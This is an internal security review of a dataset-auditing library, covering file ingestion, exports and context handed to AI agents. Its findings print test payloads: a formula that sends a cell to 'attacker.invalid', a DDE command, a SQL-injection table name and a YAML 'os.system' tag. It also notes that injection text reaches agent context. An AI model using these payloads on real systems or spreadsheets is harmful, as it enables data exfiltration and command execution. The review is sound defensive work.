# AIDatasetKit — Internal Security Review (CTO-035 P14: AUD-07, AUD-08, AUD-12)

- **Nature:** an internal self-review, not an independent audit. Read-only: no repository file was modified.
- **Tree:** `audit-frozen`, detached at `d50fee3`. Runtime is the same as certified `14b4003`.
- **Runtime:** Python 3.12.14, expat 2.8.5, pandas 3.0.5, numpy 2.5.2, scipy 1.18.0, scikit-learn 1.9.0, openpyxl 3.1.5 (LXML=False, DEFUSEDXML=False), xlrd 2.0.2, matplotlib 3.11.2.
- **Not installed:** pyarrow and the boosting backends. Parquet, Feather and the boosting libraries were therefore **not probed**.
- **Probe scripts:** `agent-security/probes/p01..p14`. Adversarial fixtures are in `agent-security/fixtures/`. Every probe ran under `ulimit -v`, with `python -I` where it could.
- **Out of scope / not claimed:** this library does no OS sandboxing (no seccomp, no namespaces, no rlimits of its own). Nothing here amounts to comprehensive prompt-injection prevention.

---

## 1. Controls

The Result column uses three values:
- **VERIFIED:** a probe in this review exercised the control and observed it working.
- **ASSUMED:** the control exists in code, or in a dependency default, but no probe exercised it.
- **ABSENT:** there is no such control.

| # | Control | Location | Probe | Result |
|---|---|---|---|---|
| C1 | The package has no pickle / joblib / `np.load(allow_pickle)` / `read_pickle` / `eval` / `exec` / `compile` / `yaml.load` / `shell=True` | whole package; tripwire in `security/offline.py` | Ran a grep over `aidatasetkit/` and `scan_package_for_forbidden_patterns(aidatasetkit)`. Result: `[]`, no hits apart from `re.compile`. | VERIFIED (absence today). The tripwire itself is narrow, see SEC-014. |
| C2 | Transform recipes accept no expressions or callables; `filter_rows` and `derive_column` use a closed set of operators; there is no `DataFrame.query`/`eval` | `transform/operations.py:105-307`, `cli/main.py:781-817` | grep for `.query(` and `.eval(` found nothing; read the handlers | VERIFIED |
| C3 | SQLite is opened read-only (`mode=ro`, `PRAGMA query_only`, DEFENSIVE, TRUSTED_SCHEMA=0, no load_extension). The table name comes from a catalog allowlist and is quoted. | `ingestion/sqlite.py:39-41, 85-117, 136-154` | p04. `table='victim"; DROP TABLE victim; --'` → `MalformedInputError ... has no ordinary table named`. The real table `t"; DROP TABLE victim; --` loaded `(1,1)` and safely. View `v` and `sqlite_master` were refused. Afterwards `victim` still had 1 row, the DB mtime was unchanged, and no sidecar files appeared. | VERIFIED |
| C4 | SQLite row, column and cell counts and field length are checked before `fetchall` | `sqlite.py:129-132, 286-328` | p04: a 2,000,000-char text → `FieldLengthLimitError (2000000 > 1000000)` | VERIFIED |
| C5 | XML: no external entities, no DTD fetch, billion-laughs blocked | `ingestion/xml_table.py:42`. The protection comes from **stdlib expat 2.8.5**, not from library code. | p01/p02. The billion-laughs file → `limit on input amplification factor ... breached`. SYSTEM entity in an attribute → `reference to external entity in attribute`. In text → `undefined entity &x;`. External DTD → parsed, DTD not loaded. | VERIFIED. Depends on the environment: needs expat ≥ 2.4.1. |
| C6 | YAML uses a restricted parser: no tags, anchors, aliases, merge keys or flow collections | `ingestion/yaml_table.py:168-172` | p04: `!!python/object/apply:os.system` and `&x`/`*x` → `MalformedInputError unsupported YAML constructs` | VERIFIED |
| C7 | xlsx with VBA is refused; formulas are not evaluated (`data_only=True`) | `ingestion/excel.py:131-137` | A `macro.xlsx` with an added `xl/vbaProject.bin` → `MalformedInputError carries VBA macros`. An uncached `=1+1` → read as `None`. | VERIFIED |
| C8 | xlsx row, column and cell budgets are checked from the declared dimensions before the cells are materialised | `excel.py:200-228` | An honest 5000-row file with `max_rows=10` → `RowLimitError`. With a **forged** `<dimension>` the check passes and the data is silently truncated. | VERIFIED for honest files; **defeated** by SEC-001 |
| C9 | xlsx `max_field_length` | `excel.py:246-261` | It fires, but only **after** the cell is materialised (SEC-002) | VERIFIED (late) |
| C10 | `max_source_bytes` is checked with `stat()` before any reader runs | `ingestion/loader.py:165-172` | Exercised implicitly by every probe. The check measures on-disk bytes, not decompressed bytes, and races with the read (SEC-007). | VERIFIED (narrow) |
| C11 | CSV/TSV: a streaming `csv` validation pass enforces width, rows, cells and field length before `pandas.read_csv`. A pandas/csv row/column cross-check follows. | `ingestion/delimited.py:271-357`, `loader.py:324-348` | p04: a 5M-char CSV field → `FieldLengthLimitError` | VERIFIED. Caveats: SEC-006 and SEC-007. |
| C12 | Only regular files; a `str` source is refused | `loader.py:99-103, 161-164` | p04: symlink → `/dev/zero` → `not a regular file`. A `str` path → `UnsupportedFormatError`. | VERIFIED |
| C13 | Join projected-row/column/cell guard before `pd.merge`, plus a post-merge check | `transform/join.py:183-226, 318-340` | p05: a 5000×5000 Cartesian join → `projected rows exceed the limit (25000000 > 1000000)` in 0.01 s at 131 MB RSS. Object and mixed-type keys were refused the same way. | VERIFIED |
| C14 | Pivot projected-size guard | `transform/reshape.py:243-255` | This guard is bypassed for a multi-column index (SEC-003) | VERIFIED (single index only); **defeated** |
| C15 | Multi-value split limits (cell length, values per cell, total values) | `transform/multivalue.py:204-350` | Code reading only | ASSUMED |
| C16 | Published file-name allowlist (one component, no leading dot, `manifest.json` reserved) | `evidence/publication.py:90, 416-427` | p09: `../escape.txt`, `/etc/x`, `.hidden`, `a/b`, `..`, `a\..\b`, `manifest.json` and a NUL all → `PublicationError`. No escape file was created. | VERIFIED. A trailing newline is accepted (SEC-013). |
| C17 | Exclusive create (`open(...,"xb")`) and unguessable staging/run ids (UUID4) | `publication.py:164-175, 366-371, 430-432` | Code reading only | ASSUMED |
| C18 | The reader checks `CURRENT`'s run_id regex, the manifest digest and that the file set is exactly the manifest's | `publication.py:261-357` | p09: `run_id "../../outside"` → `CorruptPublicationError ... not a run identifier` | VERIFIED. Symlinks are followed and reads are unbounded (SEC-011). |
| C19 | Artifacts redact values by default: the most frequent value and the values quoted in findings are hashed | `evidence/builder.py:494-590` | p08: CLI audit on a canary dataset. The only canaries in `audit.json` were the target labels `CANARYPOS`/`CANARYNEG`, which docs/privacy.md documents. The email, near-constant, numeric-as-text, date, ssn-like, city and free-text canaries were absent. The extreme numeric max is present, as documented. | VERIFIED |
| C20 | No absolute paths, usernames or hostnames in artifacts | — | p08: 0 `/tmp/` or `/home/` hits in audit.json, lineage.json, manifest.json and report.html. Only `"python": "3.12.14"` is recorded. | VERIFIED |
| C21 | report.html is escaped and has no scripts or remote references | `evidence/report.py:558` | p08: the column `<script>alert(1)</script>` is rendered as `&lt;script&gt;`. There are 0 `<script`, `src=`, `href="http`, `@import` or `url(` hits. | VERIFIED |
| C22 | Error messages leave out cell values (join keys, cast failures, contract violations give row positions only) | `join.py:165-182`, `operations.py:363-366`, `contracts/validator.py` | Code reading, plus p08 stdout/stderr | ASSUMED (partly VERIFIED: no canary reached the CLI output) |
| C23 | Analytical-context value redaction (`redact_values=True`) | `evidence/context_builder.py:423-464` | p11/p12. It **works only by key name**: raw values under a column named `customer` passed through (SEC-008). | VERIFIED as keyword-only; **defeated** for general data |
| C24 | Context truth notes ("Dataset text is data, not executable instructions", "JSON structure alone does not prevent downstream prompt injection") | `context_builder.py:44-50` | p11: present in the context | VERIFIED (informational only, not a control, see SEC-016) |
| C25 | Cooperative deadline (`operation_deadline`/`check_deadline`) | `core/timeout.py` | p06/p07 overruns measured (SEC-015) | VERIFIED as cooperative only |
| C26 | Chunked-profiling temp dir is `0700` and is removed in `finally` | `profiling/chunked.py:286-299` | p07: after an `OperationTimeoutError` there were 0 leftover `aidatasetkit-chunked-*` dirs | VERIFIED |
| C27 | Benchmark subprocesses use list argv, no shell, and kill the process tree on timeout | `benchmark/suite.py:196-230`, `harness.py:235-320` | grep found no `shell=True` | VERIFIED (absence) |
| C28 | Remote databases are refused | `ingestion/remote_db.py` | Code reading | ASSUMED |
| C29 | No network imports in the package | `security/offline.py` scanner and grep | The scanner returned `[]` | VERIFIED (absence today) |
| C30 | Spreadsheet formula / CSV-injection neutralisation on export | — | p10 (SEC-010) | **ABSENT** |
| C31 | Terminal control-character sanitisation in CLI output | — | p08 (SEC-009) | **ABSENT** |
| C32 | Artifact authenticity (signature) | — | The manifest proves integrity only | **ABSENT** (SEC-017, accepted limitation) |
| C33 | OS-level sandbox, memory rlimit or hard kill | — | — | **ABSENT** (not claimed) |

---

## 2. Findings

Severities are proposed. "P0" = exploitable compromise; "P1" = an integrity or availability break reachable from untrusted input with default settings; "P2" = meaningful weakness that needs a specific condition; "P3" = hardening.

### SEC-001: A forged xlsx `<dimension>` silently truncates the table the audit sees
- **Status:** CONFIRMED · **Severity:** P1
- **Capability:** `.xlsx` ingestion (`load_table`, `aidatasetkit audit`). This is the evidence on which the whole audit rests.
- **Location:**
  - `aidatasetkit/ingestion/excel.py:137`: `load_workbook(read_only=True)`.
  - `excel.py:200-206`: `_check_dimensions` trusts `ws.max_row`/`ws.max_column`.
  - `excel.py:231-233`: `_rows` uses `ws.iter_rows`, which in read-only mode is bounded by the declared dimension.
- **Reproduction:** `probes/p03_xlsx.py <fixtures> <tree> dim`. It builds a 5000-data-row workbook with openpyxl and rewrites `xl/worksheets/sheet1.xml` to `<dimension ref="A1:B2"/>`. Then run `aidatasetkit audit fixtures/forged_dim.xlsx --output out-xlsx`.
- **Evidence:**
  ```
  honest.xlsx RowLimitError honest.xlsx exceeds the row limit (5000 data rows > 10).
  forged_dim.xlsx LOADED shape (1, 2) with max_rows=10,max_cells=100
  openpyxl full-mode rows (what Excel shows): 5001
  Dataset:  forged_dim.xlsx
            1 rows x 2 columns
  load_table default limits: (1, 2) warnings: ()
  ```
- **Expected vs actual:**
  - Expected: the reader loads every row Excel shows (5000), or refuses because the declared and actual extents disagree.
  - Actual: it loads 1 row, raises no warning, and the fingerprint and verdict describe a table that is not the file. This also bypasses the row and cell limits: the bytes are still parsed, but the limits are judged against the forged numbers.
- **Business impact:** this defeats the product promise ("prove what happened between your data and your model"; "never a wrong table"). Anyone who supplies a spreadsheet can hide rows from the quality, leakage and PII checks while Excel and other tools show the full data. A signed-off audit would be false.
- **Remediation:**
  - Do not trust the `<dimension>` element. Either iterate with `ws.reset_dimensions()` (then the true extent is only known after streaming), or stream rows and enforce the row and cell budgets incrementally while counting.
  - After reading, compare the streamed extent with the declared one. Refuse on mismatch (`MalformedInputError`), or at minimum record a warning.
  - Refuse when the `<dimension>` element is missing; today that already gives `EmptyInputError`, which is wrong for valid files.
- **Acceptance criterion:** a regression test with the `forged_dim.xlsx` fixture either loads 5000 data rows or raises `MalformedInputError` naming the dimension mismatch. No loaded table may hold fewer rows than the sheet XML contains.

### SEC-002: xlsx decompression bomb exhausts memory before any limit fires
- **Status:** CONFIRMED · **Severity:** P1
- **Capability:** `.xlsx` ingestion.
- **Location:**
  - `ingestion/loader.py:165-172`: the limit is on compressed bytes on disk.
  - `excel.py:137`: openpyxl parses the shared strings when the workbook is opened.
  - `excel.py:233`: all cells are materialised.
  - `excel.py:246-261`: field length is checked only after that.
- **Reproduction:** `probes/p03_xlsx.py ... bomb` then `... run`, under `ulimit -v 12000000`. The fixture has a single inline-string cell of 400,000,000 `A`s, deflated, with an honest dimension `A1:A2`.
- **Evidence:**
  ```
  bomb.xlsx bytes on disk 393564
  bomb.xlsx FieldLengthLimitError bomb.xlsx exceeds the field length limit (400000000 > 1000000).
  elapsed 3.5s peak_rss_MB=845
  ```
  That is about a 2150× amplification from a 384 KiB file. The default `max_source_bytes` is 64 MiB, so a file near that size can demand far more memory than any host has.
- **Expected vs actual:**
  - Expected: refused before decompression exceeds a bounded budget.
  - Actual: the structured refusal arrives only after the whole value is in memory. A larger file ends in MemoryError or an OOM kill instead.
- **Business impact:** any service or CI job that audits uploaded spreadsheets can be crashed by a small file (denial of service). An OOM kill also skips the library's structured error and cleanup paths.
- **Remediation:**
  - Before calling openpyxl, inspect the ZIP central directory. Refuse when the sum of `file_size` (uncompressed), or the compression ratio of any member (for example > 100×), exceeds a new `max_uncompressed_bytes` limit (default on the order of `max_source_bytes × 8`). Also cap the member count.
  - Optionally stream-decompress `sharedStrings.xml` and the sheet with a byte budget.
- **Acceptance criterion:** `bomb.xlsx` is refused with a `LibraryResourceLimitError` subclass (`limit_name="max_uncompressed_bytes"` or similar), with peak RSS < 200 MB in the probe.

### SEC-003: Pivot with a multi-column index materialises a Cartesian product the projection does not count
- **Status:** CONFIRMED · **Severity:** P2
- **Capability:** `pivot` transform (`apply_transform`, and CLI transform recipes).
- **Location:**
  - `transform/reshape.py:243-255`: the projection counts observed index combinations (`drop_duplicates`).
  - `reshape.py:257-265`: `pd.pivot_table(..., dropna=False)` reindexes to the full product of the index levels.
  - `reshape.py:274`: the output limit is checked only after that.
- **Reproduction:** `probes/p05_join_pivot.py` and `probes/p06_pivot_oom.py <tree> 15000`. The input frame has `a = b = arange(n)`, `c = "x"` and `v = 1`. The call is `pivot_operation(index=("a","b"), columns="c", values="v")`.
- **Evidence:**
  ```
  n=3000:  pivot output rows exceed the limit (9000000 > 1000000).  elapsed 2.30s peak_rss_MB=450
  n=15000: MemoryError Unable to allocate 1.68 GiB for an array with shape (2, 225000000)   elapsed 13.1s peak_rss_MB=2496
  ```
  The n=15000 run also passed `timeout_seconds=1.0`, and the deadline was never observed.
- **Expected vs actual:**
  - Expected: a 15,000-row input is either pivoted to 15,000 rows or refused by the projected guard.
  - Actual: pandas allocates n² rows, and the call fails with a raw `MemoryError` (or an OOM kill).
- **Business impact:** a data-driven denial of service from a fixed, legitimate recipe. Also, with `dropna=False` the output silently contains n² mostly-empty rows (a correctness issue) whenever the result does stay under the limits.
- **Remediation:**
  - Use `dropna=True` for the row axis, or `observed=True` with categorical handling, so the output matches the observed combinations.
  - Or compute the projection as the product of `nunique` per index column when `dropna=False` is intended.
  - Add a test with two independent index columns.
- **Acceptance criterion:** `p06` with n=15000 returns 15,000 rows or raises `TransformResourceLimitError` before allocation, with peak RSS < 300 MB.

### SEC-004: XML is parsed whole before `max_records` or any other limit applies (about 24× amplification)
- **Status:** CONFIRMED · **Severity:** P2
- **Capability:** `.xml` ingestion.
- **Location:** `ingestion/xml_table.py:42` (`ET.parse(path)` builds the full tree), then `:57-62`, where the record limit is applied while walking the already-built tree.
- **Reproduction:** `probes/p02_xml_mem.py <fixtures> <tree> gen`, then `run`. The fixture is 60 MB of `<r/>`, about 15M elements, under the 64 MiB default.
- **Evidence:**
  ```
  size MB 60.000013
  many_rows MalformedInputError many.xml row element 'r' has no attributes or fields.
  elapsed 11.25s peak_rss_MB=1447
  ```
  The baseline RSS is about 76 MB.
- **Expected vs actual:**
  - Expected: memory bounded by `max_records`; the parse stops at record 1,000,001.
  - Actual: about 1.4 GB is allocated before the first record is inspected.
- **Business impact:** concurrent XML uploads in a service multiply this amplification. It is bounded at default limits, but an operator who raises `max_source_bytes` gets about 24× that in RAM.
- **Remediation:** parse with `ET.iterparse(events=("start","end"))`. Count rows and enforce `max_records`, `max_columns` and field length incrementally, and `elem.clear()` each processed row.
- **Acceptance criterion:** the `many.xml` probe raises a limit error with peak RSS < 200 MB.

### SEC-005: `max_field_length` is not enforced for JSON, JSONL, YAML or XML (or Parquet/Feather)
- **Status:** CONFIRMED (JSON, YAML, XML) · SUSPECTED (Parquet/Feather, not probed) · **Severity:** P3
- **Capability:** `IngestionLimits.max_field_length`.
- **Location:**
  - `yaml_table.py:212-238`: no length check.
  - `xml_table.py:81-93`: no length check.
  - `json_text.py:274-281`: only the aggregate `max_record_chars`.
  - `columnar.py:92-146`: no check.
  - `cli/main.py:288` describes the option as "Maximum CSV/TSV field characters". The dataclass (`ingestion/types.py:390-397`) presents it as a general limit.
- **Reproduction:** `probes/p04_sqlite_text.py`.
- **Evidence:**
  ```
  yaml_field_5M_vs_max_field_length_1M LOADED (1, 1)
  xml_field_5M_vs_max_field_length_1M LOADED (1, 1)
  json_field_5M_vs_max_field_length_1M LOADED (1, 1)
  csv_field_5M_vs_max_field_length_1M FieldLengthLimitError
  ```
- **Expected vs actual:** the same limit should apply to every textual reader. A 5M-char field is refused for CSV, SQLite and xlsx but accepted for YAML, XML and JSON. For YAML and XML the only bound is the 64 MiB file size.
- **Business impact:** limits behave inconsistently across formats, which an operator configuring limits would not expect. Downstream profiling and hashing of huge strings costs CPU and memory.
- **Remediation:** apply one shared field-length check in `_records_frame` (`loader.py`) for every record-based reader, and an Arrow `pc.utf8_length`/`binary_length` max check before `to_pandas` for columnar files. If a format is deliberately excluded, document it in the `IngestionLimits` docstring.
- **Acceptance criterion:** the three probe files raise `FieldLengthLimitError` under default limits.

### SEC-006: The process-global `csv.field_size_limit` is mutated, so concurrent loads bypass `max_field_length`
- **Status:** CONFIRMED · **Severity:** P2
- **Capability:** CSV/TSV ingestion when used from several threads (web workers, thread pools).
- **Location:** `ingestion/delimited.py:121-123` and `150-157` (`_field_size_limit(None)` sets the global limit to 2³¹-1 during detection), and `:296-299, 356` (`_validate` sets and restores the global).
- **Reproduction:** `probes/p14_csv_global.py`. Two threads repeatedly load a small CSV while the main thread loads a CSV with a 200,000-char field under `max_field_length=1000`.
- **Evidence:**
  ```
  baseline single-thread: FieldLengthLimitError (correct)
  concurrent: oversize field ACCEPTED 116 times, refused 112 times (limit 1000, field 200000)
  ```
- **Expected vs actual:** the limit should hold per call. In practice about half the calls accepted the oversize field. The reverse interleaving can also wrongly refuse valid files, and other code in the process that uses `csv` sees its limit changed.
- **Business impact:** a resource limit fails silently under concurrency. The results are also nondeterministic, which conflicts with the reproducibility claims.
- **Remediation:** never touch the global. Enforce the field length yourself (for example `max(map(len, record))` per record in `_validate`, or a wrapping reader), or serialise the global mutation with a module lock held for the whole validate pass (simpler, but it serialises loads).
- **Acceptance criterion:** p14 reports 0 accepted over 20 s. A test asserts that `csv.field_size_limit()` is unchanged during and after `load_table`.

### SEC-007: TOCTOU between validation and parse: the file is re-opened by pandas after the limits were checked
- **Status:** CONFIRMED (with a simulated concurrent writer) · **Severity:** P3
- **Capability:** CSV/TSV ingestion; the byte limit for all formats.
- **Location:** `loader.py:165-167` (`stat()`), `:324` (`plan_delimited` opens the file), `:326-332` (`pd.read_csv` re-opens the path). The shape cross-check at `:343` catches only a row or column count change.
- **Reproduction:** `probes/p13_toctou.py` swaps the file contents after `plan_delimited` returns: same shape, one field of 50M chars.
- **Evidence:**
  ```
  loaded after swap with max_source_bytes=1024, max_field_length=10 -> shape (1, 2) field len 50000000 file bytes now 50000007
  ```
- **Expected vs actual:**
  - Expected: what is parsed is what was validated.
  - Actual: the size and field-length limits can be bypassed by anyone who can write the input path during the load.
- **Business impact:** low. It needs local write access to the input path at the right moment, as in shared upload directories or watched folders.
- **Remediation:** open the file once and hold the descriptor. Validate and parse from the same handle: `pd.read_csv(handle)` after `seek(0)`, or read the bytes into memory under the byte limit. Also compare `fstat` size and mtime before and after.
- **Acceptance criterion:** p13 raises `FieldLengthLimitError` or `MalformedInputError`.

### SEC-008: Analytical-context redaction is keyword-based; raw values pass with `redact_values=True`
- **Status:** CONFIRMED · **Severity:** P2
- **Capability:** `build_analytical_context(..., redact_values=True)` together with `result_payload(...)`: the context handed to AI agents.
- **Location:**
  - `evidence/context_builder.py:423-464`: redaction only by key name, from a fixed set such as `email`, `token` and `value`.
  - `evidence/agent_context.py:96-109`: result rows go under `"results"`, keyed by the original column names.
  - The docstring at `agent_context.py:18-19` says "redaction apply unchanged".
- **Reproduction:** `probes/p11_ctx_detail.py` (column named `email`) and `probes/p12_ctx_customer.py` (same data, column named `customer`). Both group-aggregate by the text column and then call `build_analytical_context(statistics=result_payload(res))`.
- **Evidence:**
  ```
  [column 'email']    redact True  | canary present: False
  [column 'customer'] redact True  | canary present: True | injection text present: True
  ```
  `payload results: [{'customer': 'CANARY_bob@private.example', 'total': 3.0}, ...]`
- **Expected vs actual:**
  - Expected: under the default `redact_values=True`, raw data values do not reach the context. That is how the artifact path behaves (C19).
  - Actual: whether values are redacted depends entirely on the column's name. Group keys, which are often identifiers or emails, are passed verbatim.
- **Business impact:** personal data leaks into prompts or logs sent to an LLM provider, while the caller believes the default protects them. It is also inconsistent with the artifact privacy model in docs/privacy.md.
- **Remediation:**
  - Make `result_payload` aware of the redaction setting. When redacting, hash string cells (and object-typed group keys) the same way the artifact builder does (`sha256:` digests). Keep numeric aggregates.
  - Or refuse to attach `results` when `redact_values=True` unless the caller passes an explicit `include_values=True`.
  - Document that key-name redaction is a backstop, not the control.
- **Acceptance criterion:** p12 reports `canary present: False` with `redact_values=True` and `True` only with `redact_values=False`.

### SEC-009: CLI prints data-derived text (column names, finding messages) to the terminal without neutralising control characters
- **Status:** CONFIRMED · **Severity:** P3
- **Capability:** the `aidatasetkit audit` summary.
- **Location:** `cli/main.py:707, 712, 717, 737, 744`.
- **Reproduction:** `probes/p08_leak.py` creates `fixtures/evilnames.csv` with a header `"\x1b]0;PWNED-TITLE\x07\x1b[31mred"`. Run `aidatasetkit audit fixtures/evilnames.csv --target y --output out-evil`.
- **Evidence:** in stdout, viewed with `cat -v`:
  ```
  13:  - ^[]0;PWNED-TITLE^G^[[31mred: Column '\x1b]0;PWNED-TITLE\x07\x1b[31mred' holds the single value sha256:...
  ```
  The `where` prefix is printed raw. The `!r` form inside the message is escaped. report.html also contains 2 raw ESC bytes; they are inert in HTML.
- **Expected vs actual:** untrusted names should be printed escaped. Here the raw ESC/OSC sequences reach the terminal, so the file can change the window title, recolour output or spoof lines. Some terminals have had OSC-related vulnerabilities.
- **Business impact:** an analyst or CI log viewer can be shown misleading output, for example a fake "Verdict: PASS" line. Low.
- **Remediation:** pass every data-derived string printed by the CLI through a sanitiser that replaces C0/C1 control characters (except none) with `\xNN` escapes or `repr` form. Consider stripping C0 characters from `report.html` text too.
- **Acceptance criterion:** `grep -c $'\x1b'` on the CLI stdout for `evilnames.csv` is 0.

### SEC-010: `export_excel` writes untrusted strings starting with `=` as live formulas; neither export neutralises formula prefixes
- **Status:** CONFIRMED · **Severity:** P2
- **Capability:** `visualization.exports.export_excel`, `export_csv`, and CLI `transform --output`.
- **Location:** `visualization/exports.py:65` (`frame.to_excel`), `exports.py:44` (`frame.to_csv`), `cli/main.py:820`.
- **Reproduction:** `probes/p10_ctx_export.py`.
- **Evidence:**
  ```
  xlsx cell A2 data_type= f value= '=HYPERLINK("http://attacker.invalid/?d="&B2,"click")'
  xlsx cell A3 data_type= s value= "+cmd|' /C calc'!A0"
  csv first data line: "=HYPERLINK(""http://attacker.invalid/?d=""&B2,""click"")",1
  ```
- **Expected vs actual:**
  - Expected: a data export keeps cell text as text.
  - Actual: in the .xlsx a dataset string becomes an executable formula (`data_type='f'`). The CSV carries the classic CSV-injection payloads unchanged.
- **Business impact:** opening an exported report in Excel can exfiltrate neighbouring cells through HYPERLINK/WEBSERVICE, or prompt DDE execution in older setups. The data provider is untrusted while the report reader trusts the tool.
- **Remediation:**
  - For xlsx, write strings via openpyxl with `cell.data_type = "s"`, or set `quotePrefix`. pandas' `to_excel` cannot opt out, so build the sheet directly.
  - For CSV, offer an `escape_formulas=True` default that prefixes `'` to cells starting with `= + - @ \t \r`. Record the choice in the ExportResult limitations.
- **Acceptance criterion:** re-reading `export.xlsx` gives `data_type == "s"` for every string cell. The CSV first field begins `"'=` when escaping is on, and the docs state the default.

### SEC-011: `read_current` treats the run directory as trusted: it follows symlinks and reads unbounded before the size check
- **Status:** CONFIRMED · **Severity:** P3
- **Capability:** `evidence.read_current` (verifying a received or shared output directory).
- **Location:** `evidence/publication.py:283` (manifest `read_bytes`), `:331-357` (`(directory / name).read_bytes()` at `:344`, size compared at `:347`).
- **Reproduction:** `probes/p09_pub.py`, cases `out4` and `out5`.
- **Evidence:**
  ```
  read_current where audit.json -> /dev/zero MemoryError     1.65s
  read_current follows symlinked member OK TOP-SECRET-CANARY
  ```
- **Expected vs actual:**
  - Expected: "refused whole" for anything other than the regular files written by `publish_run`.
  - Actual: a symlinked member is read through and reported as verified content. A symlink to a device exhausts memory, since `MemoryError` escapes the structured `CorruptPublicationError` contract.
- **Business impact:** low. A tampered output directory can make the verifier read outside the run, or crash it. Reading a secret back requires knowing its digest, so this is mainly a DoS and a trust-boundary issue.
- **Remediation:** `lstat` each entry and require `S_ISREG` (refuse symlinks), or open with `O_NOFOLLOW`. Check `st_size` against the manifest before reading, and read at most the declared bytes plus one.
- **Acceptance criterion:** both p09 cases raise `CorruptPublicationError`.

### SEC-012: `publish_run` writes outside `--output` through a pre-existing symlinked `runs/` or `.staging/`
- **Status:** CONFIRMED · **Severity:** P3
- **Capability:** `publish_run`, CLI `audit --output`.
- **Location:** `publication.py:168-170` (`mkdir(parents=True, exist_ok=True)` accepts a symlink to a directory) and `:188` (`os.rename` into it).
- **Reproduction:** `probes/p09_pub.py`, case `out2` (`out2/runs -> ../outside`).
- **Evidence:**
  ```
  publish with runs/ symlinked outside OK ...
     files written outside output dir: ['outside/2026...', 'outside/2026.../manifest.json', 'outside/2026.../audit.json']
  ```
- **Expected vs actual:** SECURITY.md states the tool "writes nothing outside the output directory". With a planted symlink it does.
- **Business impact:** this matters only when the output directory is shared with a less-trusted user, such as a world-writable or shared CI workspace. Exclusive create (`"xb"`) prevents clobbering existing files.
- **Remediation:** after `mkdir`, `lstat` `output/runs` and `output/.staging`, and refuse symlinks. Optionally use `os.open(..., O_DIRECTORY|O_NOFOLLOW)` with dir-fd relative operations on POSIX. Qualify the sentence in SECURITY.md.
- **Acceptance criterion:** the p09 `out2` case raises `PublicationError` and nothing appears under `outside/`.

### SEC-013: The published-name regex accepts a trailing newline
- **Status:** CONFIRMED · **Severity:** P3
- **Capability:** `publish_run` (Python API; the CLI uses fixed names).
- **Location:** `publication.py:90` (`^...$` with `re.match`; `$` matches before a final `\n`) and `:421`.
- **Reproduction and evidence:**
  ```
  publish_run(out, {'audit.json\n': 'x'})  -> published names: ['manifest.json', 'audit.json\n']; read back ok
  ```
- **Expected vs actual:** a "single path component" of `[A-Za-z0-9._-]` should be accepted; here a newline in the filename is accepted too.
- **Business impact:** minimal. It causes confusing filenames and possible log or line-oriented tooling confusion.
- **Remediation:** use `re.fullmatch` or `\Z`. `_RUN_ID` (`:87`) has the same pattern; it is not exploitable there because run ids are generated internally.
- **Acceptance criterion:** `'audit.json\n'` raises `PublicationError`.

### SEC-014: The offline / unsafe-deserialization tripwire covers only literal call names
- **Status:** CONFIRMED · **Severity:** P3
- **Capability:** `security/offline.py`, used by `tests/unit/test_g10_w4_security_guards.py` as the static guard behind the "no unsafe deserialization / offline" claims.
- **Location:** `security/offline.py:253-346`.
- **Reproduction:** run `scan_package_for_forbidden_patterns(fixtures/fakepkg)`. The fixture contains:
  - `pd.read_pickle`
  - `np.load(allow_pickle=True)`
  - `getattr(builtins,"ev"+"al")`
  - `importlib.import_module("pick"+"le")`
  - `compile(...)`
  - `subprocess.run(..., shell=True)`
  - `xml.dom.minidom`
  - `joblib.load`
- **Evidence:** `fake package violations: []`
- **Expected vs actual:** a guard named for "safe deserialization" should flag `read_pickle`, `np.load` and `joblib`. It flags none of the eight patterns. The real package is clean today (C1), but the guard would not catch a regression of these kinds.
- **Business impact:** a future change could quietly break a safety claim the certification relies on.
- **Remediation:**
  - Add `pandas.read_pickle`/`pd.read_pickle`, `numpy.load` (or `np.load` with `allow_pickle`), `joblib`, `dill`, `cloudpickle`, `marshal`, `compile`, `__import__`, `importlib.import_module` with non-constant args, `subprocess` with `shell=True`, `xml.dom.minidom`/`xml.sax`/`lxml` to the forbidden sets.
  - Flag `getattr(builtins, ...)`.
  - State in the docstring that it is a tripwire, not a proof.
- **Acceptance criterion:** the fakepkg fixture yields at least 8 violations, and the real package still yields `[]`.

### SEC-015: The deadline is cooperative only; native steps and unsupported calls overrun it without bound
- **Status:** ACCEPTED_LIMITATION (documented in `core/timeout.py:10-19`; measured here) · **Severity:** P2 (proposed, for operators who rely on it)
- **Capability:** `timeout_seconds` / `operation_deadline`.
- **Location:**
  - `core/timeout.py` (whole module).
  - Safe points: `transform/executor.py:89, 106`.
  - `profiling/chunked.py:284`: `plan_delimited`'s full validation pass runs before the first chunk safe point.
  - `load_table` has no safe points.
- **Reproduction:** `probes/p07_timeout.py`, `probes/p06_pivot_oom.py`.
- **Evidence:**
  ```
  apply_transform(sort 1M str rows): budget=0.01s wall=3.054s overrun=3.044s -> OperationTimeoutError observed=3.024s
  load_table inside operation_deadline(0.01): budget=0.01s wall=1.854s overrun=1.844s -> COMPLETED
  profile_delimited_chunks deadline 0.05: budget=0.05s wall=1.261s overrun=1.211s -> OperationTimeoutError
  DataProfiler.profile single 1M-row text column, deadline 0.01: wall=0.331s -> OperationTimeoutError
  check_deadline in worker thread after expiry: -> COMPLETED (deadline not visible in pool thread)
  pivot n=15000 with timeout_seconds=1.0: MemoryError after 13.1s (deadline never observed)
  ```
- **Expected vs actual:** the code behaves as documented. A timeout does **not** stop long native work: the sort ran to completion (3 s) and its result was then discarded. A memory blow-up inside one native step is not interrupted at all.
- **Business impact:** a host must not use `timeout_seconds` as a DoS control for untrusted input.
- **Remediation:**
  - Keep the docs, and add an operator note: run untrusted work in a subprocess with an OS-level wall clock and memory rlimit (the benchmark suite already does this for itself).
  - Add a safe point inside `plan_delimited`'s validation loop (every N records) and in `load_table`'s record loops.
- **Acceptance criterion:** the docs state explicitly that hard limits require process isolation. `profile_delimited_chunks` with a 0.05 s deadline on the 1M-row file stops in < 0.3 s.

### SEC-016: Untrusted dataset text (column names, group keys, free text) reaches the analytical context verbatim
- **Status:** ACCEPTED_LIMITATION · **Severity:** P3
- **Capability:** the G9/G12 agent context.
- **Location:** `context_builder.py:44-50` (truth notes); column names in all sections.
- **Evidence (p11):** `column-name injection text reaches context (redact on): True`. The truth notes are present.
- **Expected vs actual:** the library labels dataset text as data and says JSON structure does not prevent prompt injection. It provides no prompt-injection prevention and none is claimed here.
- **Remediation:** downstream agents must treat the context as untrusted input. Optionally provide a field that lists data-derived strings so hosts can quote or fence them.
- **Acceptance criterion:** the README/agent docs carry the same warning next to the API.

